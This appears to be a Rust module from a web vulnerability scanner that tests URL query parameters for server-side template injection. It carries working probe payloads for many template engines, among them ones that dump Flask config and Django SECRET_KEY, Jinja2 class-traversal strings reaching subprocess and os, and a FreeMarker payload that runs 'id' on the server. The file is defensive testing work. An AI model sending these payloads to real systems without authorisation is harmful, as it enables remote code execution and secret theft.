use anyhow::Result;
use url::Url;

use super::Scanner;
use crate::client::HttpClient;
use crate::output::{Finding, Severity};

pub struct SstiScanner;

impl SstiScanner {
    pub fn new() -> Self {
        Self
    }
}

struct SstiProbe {
    payload: &'static str,
    expected: &'static str,
    engine: &'static str,
}

const SSTI_PROBES: &[SstiProbe] = &[
    // Jinja2 / Twig / Django
    SstiProbe { payload: "{{7*7}}", expected: "49", engine: "jinja2/twig" },
    SstiProbe { payload: "{{7*'7'}}", expected: "7777777", engine: "jinja2" },
    SstiProbe { payload: "${7*7}", expected: "49", engine: "freemarker/velocity" },
    SstiProbe { payload: "#{7*7}", expected: "49", engine: "ruby-erb/java-el" },
    SstiProbe { payload: "<%= 7*7 %>", expected: "49", engine: "erb/ejs" },
    SstiProbe { payload: "{7*7}", expected: "49", engine: "smarty" },
    SstiProbe { payload: "{{=7*7}}", expected: "49", engine: "handlebars" },
    SstiProbe { payload: "#set($x=7*7)${x}", expected: "49", engine: "velocity" },
    SstiProbe { payload: "{{config}}", expected: "SECRET_KEY", engine: "jinja2-flask" },
    SstiProbe { payload: "{{settings.SECRET_KEY}}", expected: "", engine: "django" },
    SstiProbe { payload: "{{self}}", expected: "TemplateReference", engine: "jinja2" },
    SstiProbe { payload: "${T(java.lang.Runtime)}", expected: "java.lang.Runtime", engine: "spring-el" },
    SstiProbe { payload: "{{request.application.__globals__}}", expected: "__builtins__", engine: "jinja2-flask" },
    // Polyglot
    SstiProbe { payload: "${{<%[%'\"}}%\\.", expected: "", engine: "polyglot-error" },
];

// RCE confirmation probes — only sent after basic SSTI is confirmed
struct RceProbe {
    payload: &'static str,
    expected: &'static str,
    engine: &'static str,
}

const RCE_PROBES: &[RceProbe] = &[
    RceProbe {
        payload: "{{''.__class__.__mro__[1].__subclasses__()}}",
        expected: "subprocess.Popen",
        engine: "jinja2",
    },
    RceProbe {
        payload: "{{''.__class__.__bases__[0].__subclasses__()}}",
        expected: "subprocess",
        engine: "jinja2",
    },
    RceProbe {
        payload: "{{cycler.__init__.__globals__.os}}",
        expected: "posix",
        engine: "jinja2",
    },
    RceProbe {
        payload: "${\"freemarker.template.utility.Execute\"?new()(\"id\")}",
        expected: "uid=",
        engine: "freemarker",
    },
];

#[async_trait::async_trait]
impl Scanner for SstiScanner {
    fn name(&self) -> &str {
        "ssti"
    }

    async fn scan(&self, client: &HttpClient, url: &str) -> Result<Vec<Finding>> {
        let mut findings = Vec::new();
        let parsed = match Url::parse(url) {
            Ok(u) => u,
            Err(_) => return Ok(findings),
        };

        let params: Vec<(String, String)> = parsed
            .query_pairs()
            .map(|(k, v)| (k.to_string(), v.to_string()))
            .collect();
        if params.is_empty() {
            return Ok(findings);
        }

        for (param_name, _) in &params {
            let mut confirmed_engine: Option<String> = None;

            // Phase 1: detect template evaluation
            for probe in SSTI_PROBES {
                if probe.expected.is_empty() {
                    continue;
                }

                let test_url = replace_param(url, param_name, probe.payload);
                if let Ok(resp) = client.get(&test_url).await {
                    if let Ok(body) = resp.text().await {
                        if body.contains(probe.expected) && !body.contains(probe.payload) {
                            confirmed_engine = Some(probe.engine.to_string());
                            findings.push(Finding {
                                finding_type: "ssti".to_string(),
                                severity: Severity::Critical,
                                url: test_url,
                                method: Some("GET".to_string()),
                                parameter: Some(param_name.clone()),
                                payload: Some(probe.payload.to_string()),
                                evidence: Some(format!(
                                    "Template engine: {} — evaluated to '{}'",
                                    probe.engine, probe.expected
                                )),
                                status_code: None,
                                extra: None,
                            });
                            break;
                        }
                    }
                }
            }

            // Phase 1b: polyglot error detection
            if confirmed_engine.is_none() {
                let polyglot = "${{<%[%'\"}}%\\.";
                let test_url = replace_param(url, param_name, polyglot);
                if let Ok(resp) = client.get(&test_url).await {
                    let status = resp.status().as_u16();
                    if let Ok(body) = resp.text().await {
                        let body_lower = body.to_lowercase();
                        let error_sigs = [
                            "template", "syntax error", "parse error", "jinja",
                            "twig", "smarty", "freemarker", "velocity",
                            "thymeleaf", "mako", "tornado", "django",
                            "expressionparser", "evaluation error",
                        ];
                        for sig in error_sigs {
                            if body_lower.contains(sig) {
                                findings.push(Finding {
                                    finding_type: "ssti-potential".to_string(),
                                    severity: Severity::High,
                                    url: test_url.clone(),
                                    method: Some("GET".to_string()),
                                    parameter: Some(param_name.clone()),
                                    payload: Some(polyglot.to_string()),
                                    evidence: Some(format!(
                                        "Template error triggered: '{sig}' in response"
                                    )),
                                    status_code: Some(status),
                                    extra: None,
                                });
                                confirmed_engine = Some("unknown".to_string());
                                break;
                            }
                        }
                    }
                }
            }

            // Phase 2: RCE confirmation (only if SSTI confirmed)
            if confirmed_engine.is_some() {
                for rce in RCE_PROBES {
                    let test_url = replace_param(url, param_name, rce.payload);
                    if let Ok(resp) = client.get(&test_url).await {
                        if let Ok(body) = resp.text().await {
                            if body.contains(rce.expected) {
                                findings.push(Finding {
                                    finding_type: "ssti-rce".to_string(),
                                    severity: Severity::Critical,
                                    url: test_url,
                                    method: Some("GET".to_string()),
                                    parameter: Some(param_name.clone()),
                                    payload: Some(rce.payload.to_string()),
                                    evidence: Some(format!(
                                        "RCE via {} — '{}' in response",
                                        rce.engine, rce.expected
                                    )),
                                    status_code: None,
                                    extra: None,
                                });
                                break;
                            }
                        }
                    }
                }
            }
        }

        Ok(findings)
    }
}

fn replace_param(url: &str, param: &str, value: &str) -> String {
    if let Ok(mut parsed) = Url::parse(url) {
        let pairs: Vec<(String, String)> = parsed
            .query_pairs()
            .map(|(k, v)| {
                if k == param {
                    (k.to_string(), value.to_string())
                } else {
                    (k.to_string(), v.to_string())
                }
            })
            .collect();
        parsed.query_pairs_mut().clear();
        for (k, v) in pairs {
            parsed.query_pairs_mut().append_pair(&k, &v);
        }
        parsed.to_string()
    } else {
        url.to_string()
    }
}
